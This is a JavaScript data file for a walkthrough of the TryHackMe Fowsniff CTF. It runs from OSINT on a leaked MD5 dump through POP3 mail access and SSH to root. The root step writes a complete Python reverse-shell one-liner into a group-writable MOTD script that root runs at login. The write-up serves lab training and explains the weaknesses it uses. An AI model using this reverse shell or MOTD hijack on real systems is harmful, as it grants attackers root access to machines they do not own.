// Fowsniff CTF (TryHackMe). seina's password and the temporary SSH password (room answers) are blurred and hidden.
import { term, fig, why, step, hidden } from "../helpers.mjs";

const KR = {};                                                                     // my machine
const K = { cwd: "/tmp" };                                                         // my machine
const MSF = { who: "shell", prompt: "msf auxiliary(scanner/pop3/pop3_login) &gt;", title: "msfconsole" };
const P = { who: "shell", prompt: "", title: "nc — POP3 on 10.49.183.247:110" };   // raw POP3 session
const S = { who: "shell", user: "baksteen", host: "fowsniff", cwd: "~" };          // ssh as baksteen
const R = { who: "shell", prompt: "#", title: "reverse shell — root@fowsniff" };
const ART = "                            _____                       _  __  __\n      :sdddddddddddddddy+  |  ___|____      _____ _ __ (_)/ _|/ _|\n   :yNMMMMMMMMMMMMMNmhsso  | |_ / _ \\ \\ /\\ / / __| '_ \\| | |_| |_\n.sdmmmmmNmmmmmmmNdyssssso  |  _| (_) \\ V  V /\\__ \\ | | | |  _|  _|\n-:      y.      dssssssso  |_|  \\___/ \\_/\\_/ |___/_| |_|_|_| |_|\n-:      y.      dssssssso               ____\n-:      y.      dssssssso              / ___|___  _ __ _ __\n-:      y.      dssssssso             | |   / _ \\| '__| '_ \\\n-:      o.      dssssssso             | |__| (_) | |  | |_) |  _\n-:      o.      yssssssso              \\____\\___/|_|  | .__/  (_)\n-:    .+mdddddddmyyyyyhy:                             |_|\n-: -odMMMMMMMMMMmhhdy/.\n.ohdddddddddddddho:                 Delivering Solutions";           // the Fowsniff login banner (printed by /opt/cube/cube.sh)
const WARN = `** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html`;

export default {
  slug: "fowsniff",
  title: "Fowsniff CTF",
  platform: "TryHackMe",
  diff: "easy",
  os: "Linux",
  date: "2026-11-14",
  room: "https://tryhackme.com/room/ctf",
  tools: ["nmap", "Google", "Hashes.com", "metasploit", "netcat", "ssh", "nano"],
  tags: ["osint", "password-leak", "md5", "pop3", "email", "ssh", "motd", "reverse-shell"],
  path: ["nmap (SSH, HTTP, POP3, IMAP)", "breach notice + hijacked X handle", "leaked MD5 dump on GitHub", "crack hashes", "POP3 as seina", "temp SSH password in email", "SSH as baksteen", "group-writable MOTD script", "root"],
  summary: "Fowsniff is a TryHackMe machine about a company that was breached. I followed the leak to a public dump of password hashes, cracked them and used one to read a staff mailbox over POP3. An email there held a temporary SSH password for a user who never changed it. For root, I edited a login banner script that runs as root on every SSH login.",
  description: "TryHackMe Fowsniff CTF walkthrough: OSINT to a leaked MD5 password dump, POP3 brute force with Metasploit, reading mail with netcat, SSH as baksteen, and a group-writable MOTD script for root.",
  sections: [
    { id: "q1", h: "Q1. What ports are open?", body:
      step(1, "Scan the target",
        term({ ...KR, cmds: ["nmap -sVC 10.49.183.247"], mark: ["22/tcp", "80/tcp", "110/tcp", "143/tcp"], out:
`Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-14 03:48 +0300
Nmap scan report for 10.49.183.247
Host is up (0.048s latency).
Not shown: 996 closed tcp ports (reset)
PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 90:35:66:f4:c6:d2:95:12:1b:e8:cd:de:aa:4e:03:23 (RSA)
|   256 53:9d:23:67:34:cf:0a:d5:5a:9a:11:74:bd:fd:de:71 (ECDSA)
|_  256 a2:8f:db:ae:9e:3d:c9:e6:a9:ca:03:b1:d7:1b:66:83 (ED25519)
80/tcp  open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Fowsniff Corp - Delivering Solutions
| http-robots.txt: 1 disallowed entry
|_/
110/tcp open  pop3    Dovecot pop3d
|_pop3-capabilities: TOP SASL(PLAIN) USER AUTH-RESP-CODE RESP-CODES UIDL PIPELINING CAPA
143/tcp open  imap    Dovecot imapd
|_imap-capabilities: LITERAL+ AUTH=PLAINA0001 more LOGIN-REFERRALS OK have IDLE SASL-IR post-login listed IMAP4rev1 Pre-login capabilities ID ENABLE
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel` }) +
        "<p>22 SSH, 80 HTTP, 110 POP3, 143 IMAP.</p>" +
        "<p>Four ports are open. Two of them are mail services (POP3 and IMAP), which is unusual for a web box and worth remembering.</p>")
    },

    { id: "q2", h: "Q2–Q3. Look around, then search for public information", body:
      step(1, "Open the website on port 80",
        fig("/images/fowsniff/website.webp", "A breach notice that names the hijacked account @fowsniffcorp.") +
        "<p>The page says employee usernames and passwords were leaked, and that the attackers hijacked the company's X (Twitter) account <code>@fowsniffcorp</code>. That handle is my lead.</p>") +

      step(2, "Search the handle",
        fig("/images/fowsniff/google.webp", "A GitHub repo berzerk0/Fowsniff and the X profile \"FowSniffCorp Pwned!\".") +
        fig("/images/fowsniff/twitter.webp", "The hijacked X profile links the dump.") +
        "<p>The X profile links a paste, and the GitHub repo <code>berzerk0/Fowsniff</code> holds the actual password dump.</p>")
    },

    { id: "q4", h: "Q4. Can you decode these MD5 hashes?", body:
      step(1, "Open the leak",
        fig("/images/fowsniff/github-leak.webp", "fowsniff.txt: user@fowsniff:md5hash for nine staff accounts.")) +

      step(2, "Crack the hashes",
        "<p>I paste the hashes into Hashes.com. They are plain unsalted MD5, so they are already in its database.</p>" +
        fig("/images/fowsniff/hashes-com.webp", "Eight of nine crack (seina's password blurred).") +
        "<p>Only stone's hash stays uncracked, and I do not need it.</p>" +
        why("MD5 is fast and has no salt here, so the same password always gives the same hash. Weak passwords like these are already in public lookup tables, and \"cracking\" is just a lookup."))
    },

    { id: "q5", h: "Q5–Q6. Brute-force POP3 with Metasploit, and seina's password", body:
      step(1, "Load the POP3 login module",
        term({ ...K, cmds: ["msfconsole"] }) +
        term({ who: "shell", prompt: "msf &gt;", title: "msfconsole", mark: ["0  auxiliary"], cmds: [{ c: "search pop3_login", out:
`
Matching Modules
================

   #  Full Name                         Disclosure Date  Rank    Check  Name
   -  ---------                         ---------------  ----    -----  ----
   0  auxiliary/scanner/pop3/pop3_login  .                normal  No     POP3 Login Utility


Interact with a module by name or index. For example info 0, use 0 or use auxiliary/scanner/pop3/pop3_login
` }, "use 0"] }) +
        "<p>The module is <code>auxiliary/scanner/pop3/pop3_login</code>.</p>") +

      step(2, "Set the target and seina's pair, then run",
        term({ ...MSF, mark: ["Success"], cmds: ["set RHOSTS 10.49.183.247", { c: "set username seina", out: "username =&gt; seina" },
          { c: "set password &lt;seina's password&gt;", out: "password =&gt; " + hidden(8) }, { c: "run", out:
`[+] 10.49.183.247:110     - 10.49.183.247:110     - Success: 'seina:${hidden(8)}' '+OK Logged in.  '
[!] 10.49.183.247:110     - No active DB -- Credential data will not be saved!
[*] 10.49.183.247:110     - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed` }] }) +
        "<p>I test the one pair I care about. For a real brute force I would load lists with <code>set USER_FILE users.txt</code> and <code>set PASS_FILE pass.txt</code>; both ways land on the same valid login. This also answers Q6: seina's mail password is the one cracked in Q4.</p>")
    },

    { id: "q7", h: "Q7–Q8. Read seina's email, and the temporary password", body:
      step(1, "Log in to POP3 by hand",
        term({ ...K, mark: ["+OK Logged in", "+OK 2 messages"], cmds: ["nc 10.49.183.247 110"], out:
`+OK Welcome to the Fowsniff Corporate Mail Server!
USER seina
+OK
PASS ${hidden(8)}
+OK Logged in.
LIST
+OK 2 messages:
1 1622
2 1280` }) +
        "<p>POP3 is plain text, so I can type the protocol myself with netcat.</p>") +

      step(2, "Read message 1",
        term({ ...P, mark: ["temporary password for SSH"], cmds: ["RETR 1"], out:
`+OK 1622 octets
Return-Path: &lt;stone@fowsniff&gt;
X-Original-To: seina@fowsniff
Delivered-To: seina@fowsniff
Received: by fowsniff (Postfix, from userid 1000)
        id 0FA3916A; Tue, 13 Mar 2018 14:51:07 -0400 (EDT)
To: baksteen@fowsniff, mauer@fowsniff, mursten@fowsniff,
    mustikka@fowsniff, parede@fowsniff, sciana@fowsniff, seina@fowsniff,
    tegel@fowsniff
Subject: URGENT! Security EVENT!
Message-Id: &lt;20180313185107.0FA3916A@fowsniff&gt;
Date: Tue, 13 Mar 2018 14:51:07 -0400 (EDT)
From: stone@fowsniff (stone)

Dear All,

A few days ago, a malicious actor was able to gain entry to
our internal email systems. The attacker was able to exploit
incorrectly filtered escape characters within our SQL database
to access our login credentials. Both the SQL and authentication
system used legacy methods that had not been updated in some time.

We have been instructed to perform a complete internal system
overhaul. While the main systems are "in the shop," we have
moved to this isolated, temporary server that has minimal
functionality.

This server is capable of sending and receiving emails, but only
locally. That means you can only send emails to other users, not
to the world wide web. You can, however, access this system via
the SSH protocol.

The temporary password for SSH is ${hidden(10)}

You MUST change this password as soon as possible, and you will do so under my
guidance. I saw the leak the attacker posted online, and I must say that your
passwords were not very secure.` }) +
        "<p>From stone: \"URGENT! Security EVENT!\" with a temporary SSH password.</p>" +
        "<p>stone sent every staff member a temporary SSH password in plain text and told them to change it.</p>") +

      step(3, "Read message 2",
        term({ ...P, mark: ["I think I just got an email from Stone"], cmds: ["RETR 2"], out:
`+OK 1280 octets
Return-Path: &lt;baksteen@fowsniff&gt;
X-Original-To: seina@fowsniff
Delivered-To: seina@fowsniff
Received: by fowsniff (Postfix, from userid 1004)
        id 101CA1AC2; Tue, 13 Mar 2018 14:54:05 -0400 (EDT)
To: seina@fowsniff
Subject: You missed out!
Message-Id: &lt;20180313185405.101CA1AC2@fowsniff&gt;
Date: Tue, 13 Mar 2018 14:54:05 -0400 (EDT)
From: baksteen@fowsniff

Devin,

You should have seen the brass lay into AJ today!
We are going to be talking about this one for a looooong time hahaha.
Who knew the regional manager had been in the navy? She was swearing like a sailor!

I don't know what kind of pneumonia or something you brought back with
you from your camping trip, but I think I'm coming down with it myself.
How long have you been gone - a week?
Next time you're going to get sick and miss the managerial blowout of the century,
at least keep it to yourself!

I'm going to head home early and eat some chicken soup.
I think I just got an email from Stone, too, but it's probably just some
"Let me explain the tone of my meeting with management" face-saving mail.
I'll read it when I get back.

Feel better,

Skyler

PS: Make sure you change your email password.
AJ had been telling us to do that right before Captain Profanity showed up.

.` }) +
        "<p>baksteen says he got an email from stone but has not read it. So he probably still has the temporary password.</p>")
    },

    { id: "q9", h: "Q9. Who sent the email? Connect over SSH", body:
      step(1, "Try SSH as stone (dead end)",
        term({ ...K, mark: ["Permission denied"], cmds: ["ssh stone@10.49.183.247"], out:
`${WARN}
stone@10.49.183.247's password:
Permission denied, please try again.` }) +
        "<p>The sender is stone, but stone set the temporary password for others and already changed his own.</p>") +

      step(2, "SSH as baksteen with the temporary password",
        term({ ...K, fold: false, cmds: ["ssh baksteen@10.49.183.247"], out:
`${WARN}
baksteen@10.49.183.247's password:

${ART}


   ****  Welcome to the Fowsniff Corporate Server! ****

              ---------- NOTICE: ----------

 * Due to the recent security breach, we are running on a very minimal system.
 * Contact AJ Stone -IMMEDIATELY- about changing your email and SSH passwords.


Last login: Tue Mar 13 16:55:40 2018 from 192.168.7.36` }) +
        "<p>It works. The login banner (the Fowsniff ASCII art and NOTICE) matters for root later.</p>")
    },

    { id: "q10", h: "Q10. What groups is this user in? Any interesting group files?", body:
      step(1, "Check my groups",
        term({ ...S, cmds: ["id"], out: "uid=1004(baksteen) gid=100(users) groups=100(users),1001(baksteen)" }) +
        "<p><code>users</code> is shared by all staff, so a file owned by that group is interesting.</p>") +

      step(2, "Find files owned by the users group",
        term({ ...S, mark: ["/opt/cube/cube.sh"], cmds: ["find / -group users -type f 2>/dev/null"], out:
`/opt/cube/cube.sh
/home/baksteen/.cache/motd.legal-displayed
/home/baksteen/Maildir/dovecot-uidvalidity
/home/baksteen/Maildir/dovecot.index.log
/home/baksteen/Maildir/new/1520967067.V801I23764M196461.fowsniff
/home/baksteen/Maildir/dovecot-uidlist
/home/baksteen/Maildir/dovecot-uidvalidity.5aa21fac
/home/baksteen/.viminfo
/home/baksteen/.bash_history
/home/baksteen/.lesshsQ
/home/baksteen/.bash_logout
/home/baksteen/term.txt
/home/baksteen/.profile
/home/baksteen/.bashrc
/sys/fs/cgroup/systemd/user.slice/user-1004.slice/user@1004.service/tasks
/sys/fs/cgroup/systemd/user.slice/user-1004.slice/user@1004.service/cgroup.procs
/sys/fs/cgroup/systemd/user.slice/user-1004.slice/user@1004.service/init.scope/tasks
/sys/fs/cgroup/systemd/user.slice/user-1004.slice/user@1004.service/init.scope/cgroup.procs
/sys/fs/cgroup/systemd/user.slice/user-1004.slice/user@1004.service/init.scope/cgroup.clone_children
/sys/fs/cgroup/systemd/user.slice/user-1004.slice/user@1004.service/init.scope/notify_on_release
/proc/1148/task/1148/environ
/proc/1148/task/1148/auxv
/proc/1148/task/1148/status
/proc/1148/task/1148/personality
/proc/1148/task/1148/limits
/proc/1148/task/1148/sched
/proc/1148/task/1148/comm
/proc/1148/task/1148/syscall
...` }) +
        "<p>Most hits are home and <code>/proc</code> noise; <code>/opt/cube/cube.sh</code> stands out.</p>") +

      step(3, "Check cube.sh",
        term({ ...S, fold: false, mark: ["parede users"], cmds: [{ c: "ls -l /opt/cube/cube.sh", out: "-rw-rwxr-- 1 parede users 851 Mar 11  2018 /opt/cube/cube.sh" },
          { c: "cat /opt/cube/cube.sh", out: `printf "\n${ART}\\n\\n"` }] }) +
        "<p>The group has <code>rwx</code>, so baksteen can edit it. Its content is exactly the banner I saw at login, so this script produces that banner.</p>")
    },

    { id: "q11", h: "Q11–Q12. Put a reverse shell in the banner script, and get root", body:
      step(1, "Start a listener",
        term({ ...K, cmds: ["nc -lvp 1234"], out: "listening on [any] 1234 ..." })) +

      step(2, "Add a Python reverse shell to cube.sh",
        term({ ...S, cmds: ["nano /opt/cube/cube.sh"] }) +
        "<p>Before: the file only prints the banner.</p>" +
        term({ who: "shell", prompt: "", title: "nano — /opt/cube/cube.sh (before)", out: `printf "\n${ART}\\n\\n"` }) +
        "<p>After: I replace it with a Python reverse shell to my IP <code>192.168.137.189</code> on port 1234.</p>" +
        term({ who: "shell", prompt: "", wrap: true, title: "nano — /opt/cube/cube.sh (after)", out:
`python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.137.189",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'` }) +
        "<p>The way I pasted it replaced the banner art. That does not break anything; the banner just stops printing.</p>") +

      step(3, "Log in again to fire it",
        term({ ...K, cmds: ["ssh baksteen@10.49.183.247"], out:
`${WARN}
baksteen@10.49.183.247's password:
Permission denied, please try again.
baksteen@10.49.183.247's password:
Permission denied, please try again.
baksteen@10.49.183.247's password:` }) +
        "<p>The wrong-password tries are just typos. On the next login the listener catches the shell:</p>" +
        term({ ...K, mark: ["root"], cmds: ["nc -lvp 1234"], out:
`listening on [any] 1234 ...
10.49.183.247: inverse host lookup failed: Unknown host
connect to [192.168.137.189] from (UNKNOWN) [10.49.183.247] 46874
/bin/sh: 0: can't access tty; job control turned off
# whoami
root` }) +
        why("On every SSH login, the system runs the MOTD (message of the day) scripts as root to build the banner, and this one calls <code>cube.sh</code>. Because the <code>users</code> group can edit <code>cube.sh</code>, any staff member can make root run their code at the next login.")) +

      step(4, "Read the flag",
        term({ ...R, cmds: [{ c: "find / -type f -name flag.txt 2>/dev/null", out: "/root/flag.txt" }, { c: "cat /root/flag.txt", out:
"    ___                        _        _      _   _             _ \n   / __|___ _ _  __ _ _ _ __ _| |_ _  _| |__ _| |_(_)___ _ _  __| |\n  | (__/ _ \\ ' \\/ _` | '_/ _` |  _| || | / _` |  _| / _ \\ ' \\(_-<_|\n   \\___\\___/_||_\\__, |_| \\__,_|\\__|\\_,_|_\\__,_|\\__|_\\___/_||_/__(_)\n                |___/" + `

 (_)
  |--------------
  |&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;|
  |    R O O T   |
  |    F L A G   |
  |&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;&amp;|
  |--------------
  |
  |
  |
  |
  |
  |
 ---

Nice work!

This CTF was built with love in every byte by @berzerk0 on Twitter.

Special thanks to psf, @nbulischeck and the whole Fofao Team.` }] }))
    }
  ]
};
